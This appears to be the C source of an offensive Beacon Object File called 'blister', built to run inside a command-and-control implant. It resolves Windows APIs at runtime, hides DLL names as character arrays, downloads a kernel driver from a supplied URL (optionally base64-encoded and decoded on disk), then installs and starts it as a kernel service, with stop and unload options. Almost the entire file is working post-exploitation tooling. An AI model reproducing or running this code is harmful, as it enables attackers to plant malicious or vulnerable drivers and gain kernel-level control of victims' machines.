#include <windows.h>
#include "beacon.h"

#ifndef CALLBACK_OUTPUT
#define CALLBACK_OUTPUT 0x0
#endif
#ifndef CALLBACK_ERROR
#define CALLBACK_ERROR 0x0D
#endif

#ifndef ERROR_SERVICE_EXISTS
#define ERROR_SERVICE_EXISTS 1073L
#endif
#ifndef ERROR_SERVICE_ALREADY_RUNNING
#define ERROR_SERVICE_ALREADY_RUNNING 1056L
#endif

extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;

typedef HMODULE (WINAPI *LoadLibraryA_t)(LPCSTR);
typedef FARPROC (WINAPI *GetProcAddress_t)(HMODULE, LPCSTR);
typedef DWORD (WINAPI *GetLastError_t)(void);
typedef LONG (WINAPI *URLDownloadToFileA_t)(void *, LPCSTR, LPCSTR, DWORD, void *);
typedef HANDLE (WINAPI *CreateFileA_t)(LPCSTR, DWORD, DWORD, void *, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *ReadFile_t)(HANDLE, void *, DWORD, LPDWORD, void *);
typedef BOOL (WINAPI *WriteFile_t)(HANDLE, const void *, DWORD, LPDWORD, void *);
typedef BOOL (WINAPI *CloseHandle_t)(HANDLE);
typedef BOOL (WINAPI *DeleteFileA_t)(LPCSTR);
typedef SC_HANDLE (WINAPI *OpenSCManagerA_t)(LPCSTR, LPCSTR, DWORD);
typedef SC_HANDLE (WINAPI *CreateServiceA_t)(
    SC_HANDLE, LPCSTR, LPCSTR, DWORD, DWORD, DWORD, DWORD, LPCSTR, LPCSTR, LPDWORD, LPCSTR, LPCSTR, LPCSTR);
typedef SC_HANDLE (WINAPI *OpenServiceA_t)(SC_HANDLE, LPCSTR, DWORD);
typedef BOOL (WINAPI *ChangeServiceConfigA_t)(
    SC_HANDLE, DWORD, DWORD, DWORD, LPCSTR, LPCSTR, LPDWORD, LPCSTR, LPCSTR, LPCSTR);
typedef BOOL (WINAPI *StartServiceA_t)(SC_HANDLE, DWORD, LPCSTR *);
typedef BOOL (WINAPI *ControlService_t)(SC_HANDLE, DWORD, LPSERVICE_STATUS);
typedef BOOL (WINAPI *QueryServiceStatus_t)(SC_HANDLE, LPSERVICE_STATUS);
typedef BOOL (WINAPI *DeleteService_t)(SC_HANDLE);
typedef BOOL (WINAPI *CloseServiceHandle_t)(SC_HANDLE);

static int bl_strlen(const char *s) {
    int n = 0;
    if (!s) return 0;
    while (s[n]) n++;
    return n;
}

static int bl_copy(char *dst, int cap, const char *src) {
    int i = 0;
    if (!dst || cap <= 0) return 0;
    if (src) {
        while (src[i] && i < cap - 1) {
            dst[i] = src[i];
            i++;
        }
    }
    dst[i] = 0;
    return i;
}

static int bl_eq_ci(const char *a, const char *b) {
    int i = 0;
    if (!a || !b) return 0;
    while (a[i] && b[i]) {
        char ca = a[i];
        char cb = b[i];
        if (ca >= 'a' && ca <= 'z') ca = (char)(ca - 'a' + 'A');
        if (cb >= 'a' && cb <= 'z') cb = (char)(cb - 'a' + 'A');
        if (ca != cb) return 0;
        i++;
    }
    return a[i] == 0 && b[i] == 0;
}

static int bl_starts_ci(const char *text, const char *prefix) {
    int i = 0;
    if (!text || !prefix) return 0;
    while (prefix[i]) {
        char ca = text[i];
        char cb = prefix[i];
        if (ca >= 'a' && ca <= 'z') ca = (char)(ca - 'a' + 'A');
        if (cb >= 'a' && cb <= 'z') cb = (char)(cb - 'a' + 'A');
        if (ca != cb) return 0;
        i++;
    }
    return 1;
}

static int bl_contains(const char *text, const char *needle) {
    int i;
    int j;
    if (!text || !needle) return 0;
    for (i = 0; text[i]; i++) {
        j = 0;
        while (needle[j] && text[i + j] == needle[j]) j++;
        if (!needle[j]) return 1;
    }
    return 0;
}

static int b64_value(unsigned char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}

static int decode_b64_file(
    CreateFileA_t create_file,
    ReadFile_t read_file,
    WriteFile_t write_file,
    CloseHandle_t close_handle,
    const char *source_path,
    const char *target_path) {
    HANDLE source;
    HANDLE target;
    unsigned char in_buf[512];
    unsigned char out_buf[384];
    DWORD got = 0;
    DWORD wrote = 0;
    unsigned int acc = 0;
    int bits = 0;
    int out_len = 0;
    int i;
    int total = 0;

    source = create_file(source_path, 0x80000000UL, 1, 0, 3, 0x80, 0);
    if (source == (HANDLE)(LONG_PTR)-1) return -1;
    target = create_file(target_path, 0x40000000UL, 0, 0, 2, 0x80, 0);
    if (target == (HANDLE)(LONG_PTR)-1) {
        close_handle(source);
        return -2;
    }
    for (;;) {
        got = 0;
        if (!read_file(source, in_buf, sizeof(in_buf), &got, 0) || got == 0) break;
        for (i = 0; i < (int)got; i++) {
            int value;
            unsigned char c = in_buf[i];
            if (c == '=') {
                i = (int)got;
                break;
            }
            value = b64_value(c);
            if (value < 0) continue;
            acc = (acc << 6) | (unsigned int)value;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out_buf[out_len++] = (unsigned char)((acc >> bits) & 0xFF);
                if (out_len == (int)sizeof(out_buf)) {
                    wrote = 0;
                    if (!write_file(target, out_buf, (DWORD)out_len, &wrote, 0) || wrote != (DWORD)out_len) {
                        close_handle(target);
                        close_handle(source);
                        return -3;
                    }
                    total += out_len;
                    out_len = 0;
                }
            }
        }
    }
    if (out_len > 0) {
        wrote = 0;
        if (write_file(target, out_buf, (DWORD)out_len, &wrote, 0) && wrote == (DWORD)out_len) {
            total += out_len;
        } else {
            close_handle(target);
            close_handle(source);
            return -4;
        }
    }
    close_handle(target);
    close_handle(source);
    return total;
}

static int next_token(char **cursor, char *end, char *out, int cap) {
    char *p = *cursor;
    int n = 0;
    while (p < end && (*p == ',' || *p == ' ' || *p == '\t' || *p == '\r' || *p == '\n')) p++;
    if (p >= end) return -1;
    while (p < end && *p != ',' && n < cap - 1) out[n++] = *p++;
    while (n > 0 && (out[n - 1] == ' ' || out[n - 1] == '\t' || out[n - 1] == '\r' || out[n - 1] == '\n')) n--;
    out[n] = 0;
    if (p < end && *p == ',') p++;
    *cursor = p;
    return n;
}

static const char *state_name(DWORD state) {
    switch (state) {
        case SERVICE_STOPPED: return "STOPPED";
        case SERVICE_START_PENDING: return "START_PENDING";
        case SERVICE_STOP_PENDING: return "STOP_PENDING";
        case SERVICE_RUNNING: return "RUNNING";
        case SERVICE_CONTINUE_PENDING: return "CONTINUE_PENDING";
        case SERVICE_PAUSE_PENDING: return "PAUSE_PENDING";
        case SERVICE_PAUSED: return "PAUSED";
        default: return "UNKNOWN";
    }
}

void go(char *args, int alen) {
    char raw[640];
    char tok[3][260];
    char mode[16];
    char driver_path[520];
    char service_name[128];
    char url[520];
    int nt = 0;
    int i = 0;
    int idx = 0;
    char *cur;
    char *end;
    HMODULE k32;
    HMODULE advapi;
    HMODULE urlmon = 0;
    GetProcAddress_t resolve;
    GetLastError_t last_error;
    LoadLibraryA_t load_lib;
    OpenSCManagerA_t open_scm;
    CreateServiceA_t create_svc;
    OpenServiceA_t open_svc;
    ChangeServiceConfigA_t change_svc;
    StartServiceA_t start_svc;
    ControlService_t control_svc;
    QueryServiceStatus_t query_svc;
    DeleteService_t delete_svc;
    CloseServiceHandle_t close_svc;
    URLDownloadToFileA_t url_dl;
    CreateFileA_t create_file;
    ReadFile_t read_file;
    WriteFile_t write_file;
    CloseHandle_t close_file;
    DeleteFileA_t delete_file;
    SC_HANDLE scm;
    SC_HANDLE svc;
    SERVICE_STATUS status;
    DWORD err;

    if (!__imp_LoadLibraryA || !__imp_GetProcAddress) {
        BeaconPrintf(CALLBACK_ERROR, "[blister] loader imports unavailable");
        return;
    }
    load_lib = (LoadLibraryA_t)__imp_LoadLibraryA;
    resolve = (GetProcAddress_t)__imp_GetProcAddress;

    bl_copy(raw, sizeof(raw), "");
    if (args && alen > 0) {
        int copy_len = alen;
        if (copy_len > (int)sizeof(raw) - 1) copy_len = (int)sizeof(raw) - 1;
        for (i = 0; i < copy_len; i++) raw[i] = args[i];
        raw[copy_len] = 0;
        while (copy_len > 0 && (raw[copy_len - 1] == '\r' || raw[copy_len - 1] == '\n' || raw[copy_len - 1] == ' ')) {
            raw[--copy_len] = 0;
        }
    }
    cur = raw;
    end = raw + bl_strlen(raw);
    while (nt < 3) {
        int n = next_token(&cur, end, tok[nt], sizeof(tok[nt]));
        if (n <= 0) break;
        nt++;
    }

    bl_copy(mode, sizeof(mode), "load");
    bl_copy(driver_path, sizeof(driver_path), "C:\\Windows\\Temp\\blister.sys");
    bl_copy(service_name, sizeof(service_name), "blister");

    if (nt > 0 && (bl_eq_ci(tok[0], "load") || bl_eq_ci(tok[0], "status") || bl_eq_ci(tok[0], "stop") ||
                   bl_eq_ci(tok[0], "unload"))) {
        bl_copy(mode, sizeof(mode), tok[0]);
        for (i = 0; mode[i]; i++) {
            if (mode[i] >= 'A' && mode[i] <= 'Z') mode[i] = (char)(mode[i] - 'A' + 'a');
        }
        idx = 1;
    }

    if (bl_eq_ci(mode, "load")) {
        if (idx < nt) bl_copy(driver_path, sizeof(driver_path), tok[idx++]);
        if (idx < nt) bl_copy(service_name, sizeof(service_name), tok[idx++]);
    } else {
        if (idx < nt) bl_copy(service_name, sizeof(service_name), tok[idx++]);
    }
    if (!driver_path[0]) bl_copy(driver_path, sizeof(driver_path), "C:\\Windows\\Temp\\blister.sys");
    if (!service_name[0]) bl_copy(service_name, sizeof(service_name), "blister");

    {
        char k32_name[] = {'k','e','r','n','e','l','3','2','.','d','l','l',0};
        char advapi_name[] = {'a','d','v','a','p','i','3','2','.','d','l','l',0};
        k32 = load_lib(k32_name);
        advapi = load_lib(advapi_name);
    }
    if (!k32 || !advapi) {
        BeaconPrintf(CALLBACK_ERROR, "[blister] required DLLs unavailable");
        return;
    }
    last_error = (GetLastError_t)resolve(k32, "GetLastError");
    open_scm = (OpenSCManagerA_t)resolve(advapi, "OpenSCManagerA");
    create_svc = (CreateServiceA_t)resolve(advapi, "CreateServiceA");
    open_svc = (OpenServiceA_t)resolve(advapi, "OpenServiceA");
    change_svc = (ChangeServiceConfigA_t)resolve(advapi, "ChangeServiceConfigA");
    start_svc = (StartServiceA_t)resolve(advapi, "StartServiceA");
    control_svc = (ControlService_t)resolve(advapi, "ControlService");
    query_svc = (QueryServiceStatus_t)resolve(advapi, "QueryServiceStatus");
    delete_svc = (DeleteService_t)resolve(advapi, "DeleteService");
    close_svc = (CloseServiceHandle_t)resolve(advapi, "CloseServiceHandle");
    if (!last_error || !open_scm || !create_svc || !open_svc || !change_svc || !start_svc || !control_svc ||
        !query_svc || !delete_svc || !close_svc) {
        BeaconPrintf(CALLBACK_ERROR, "[blister] service API resolution failed");
        return;
    }

    if (bl_eq_ci(mode, "load") && (bl_starts_ci(driver_path, "http://") || bl_starts_ci(driver_path, "https://"))) {
        char urlmon_name[] = {'u','r','l','m','o','n','.','d','l','l',0};
        bl_copy(url, sizeof(url), driver_path);
        bl_copy(driver_path, sizeof(driver_path), "C:\\Windows\\Temp\\blister.sys");
        urlmon = load_lib(urlmon_name);
        if (!urlmon) {
            BeaconPrintf(CALLBACK_ERROR, "[blister] urlmon.dll unavailable");
            return;
        }
        url_dl = (URLDownloadToFileA_t)resolve(urlmon, "URLDownloadToFileA");
        if (!url_dl) {
            BeaconPrintf(CALLBACK_ERROR, "[blister] URLDownloadToFileA unavailable");
            return;
        }
        if (bl_contains(url, "/bof/")) {
            char encoded_path[] = "C:\\Windows\\Temp\\blister.b64";
            LONG hr;
            int decoded;
            create_file = (CreateFileA_t)resolve(k32, "CreateFileA");
            read_file = (ReadFile_t)resolve(k32, "ReadFile");
            write_file = (WriteFile_t)resolve(k32, "WriteFile");
            close_file = (CloseHandle_t)resolve(k32, "CloseHandle");
            delete_file = (DeleteFileA_t)resolve(k32, "DeleteFileA");
            if (!create_file || !read_file || !write_file || !close_file || !delete_file) {
                BeaconPrintf(CALLBACK_ERROR, "[blister] file API resolution failed");
                return;
            }
            BeaconPrintf(CALLBACK_OUTPUT, "[blister] downloading base64 driver from /bof/");
            hr = url_dl(0, url, encoded_path, 0, 0);
            if (hr != 0) {
                BeaconPrintf(CALLBACK_ERROR, "[blister] driver download failed (hr=0x%x)", (unsigned int)hr);
                return;
            }
            decoded = decode_b64_file(create_file, read_file, write_file, close_file, encoded_path, driver_path);
            delete_file(encoded_path);
            if (decoded <= 0) {
                BeaconPrintf(CALLBACK_ERROR, "[blister] base64 driver decode failed (%d)", decoded);
                return;
            }
            BeaconPrintf(CALLBACK_OUTPUT, "[blister] decoded driver (%d bytes) -> %s", decoded, driver_path);
        } else {
            LONG hr;
            BeaconPrintf(CALLBACK_OUTPUT, "[blister] downloading raw driver via URL");
            hr = url_dl(0, url, driver_path, 0, 0);
            if (hr != 0) {
                BeaconPrintf(CALLBACK_ERROR, "[blister] driver download failed (hr=0x%x)", (unsigned int)hr);
                return;
            }
        }
    }

    scm = open_scm(0, 0, SC_MANAGER_ALL_ACCESS);
    if (!scm) {
        err = last_error();
        BeaconPrintf(CALLBACK_ERROR, "[blister] OpenSCManagerA failed (%d) - need SYSTEM/admin", (int)err);
        return;
    }

    if (bl_eq_ci(mode, "status") || bl_eq_ci(mode, "stop") || bl_eq_ci(mode, "unload")) {
        svc = open_svc(scm, service_name, SERVICE_ALL_ACCESS);
        if (!svc) {
            err = last_error();
            BeaconPrintf(CALLBACK_ERROR, "[blister] OpenServiceA(%s) failed (%d)", service_name, (int)err);
            close_svc(scm);
            return;
        }
        if (bl_eq_ci(mode, "status")) {
            if (!query_svc(svc, &status)) {
                err = last_error();
                BeaconPrintf(CALLBACK_ERROR, "[blister] QueryServiceStatus failed (%d)", (int)err);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[blister] service=%s state=%s", service_name, state_name(status.dwCurrentState));
            }
            close_svc(svc);
            close_svc(scm);
            return;
        }
        query_svc(svc, &status);
        if (status.dwCurrentState != SERVICE_STOPPED) {
            if (!control_svc(svc, SERVICE_CONTROL_STOP, &status)) {
                err = last_error();
                BeaconPrintf(CALLBACK_ERROR, "[blister] stop failed (%d)", (int)err);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[blister] stop requested for %s", service_name);
            }
        }
        if (bl_eq_ci(mode, "unload")) {
            if (delete_svc(svc)) {
                BeaconPrintf(CALLBACK_OUTPUT, "[blister] service %s deleted", service_name);
            } else {
                err = last_error();
                BeaconPrintf(CALLBACK_ERROR, "[blister] DeleteService failed (%d)", (int)err);
            }
        }
        close_svc(svc);
        close_svc(scm);
        return;
    }

    int created = 0;
    svc = create_svc(
        scm,
        service_name,
        service_name,
        SERVICE_ALL_ACCESS,
        SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START,
        SERVICE_ERROR_NORMAL,
        driver_path,
        0,
        0,
        0,
        0,
        0);
    if (svc) {
        created = 1;
    } else {
        err = last_error();
        if (err == ERROR_SERVICE_EXISTS) {
            svc = open_svc(scm, service_name, SERVICE_ALL_ACCESS);
            if (svc) {
                if (!change_svc(svc, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_NORMAL, driver_path, 0, 0, 0, 0, 0)) {
                    err = last_error();
                    BeaconPrintf(CALLBACK_ERROR, "[blister] ChangeServiceConfigA failed (%d)", (int)err);
                    close_svc(svc);
                    close_svc(scm);
                    return;
                }
                BeaconPrintf(CALLBACK_OUTPUT, "[blister] updated service %s -> %s", service_name, driver_path);
            }
        }
    }
    if (!svc) {
        err = last_error();
        BeaconPrintf(CALLBACK_ERROR, "[blister] CreateServiceA failed (%d)", (int)err);
        close_svc(scm);
        return;
    }
    if (created) {
        BeaconPrintf(CALLBACK_OUTPUT, "[blister] created service %s -> %s", service_name, driver_path);
    }

    if (!start_svc(svc, 0, 0)) {
        err = last_error();
        if (err == ERROR_SERVICE_ALREADY_RUNNING) {
            BeaconPrintf(CALLBACK_OUTPUT, "[blister] service %s already running", service_name);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[blister] StartServiceA failed (%d)", (int)err);
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[blister] service %s start requested", service_name);
    }
    if (query_svc(svc, &status)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[blister] service=%s state=%s", service_name, state_name(status.dwCurrentState));
    }
    close_svc(svc);
    close_svc(scm);
    BeaconPrintf(CALLBACK_OUTPUT, "[blister] done");
}
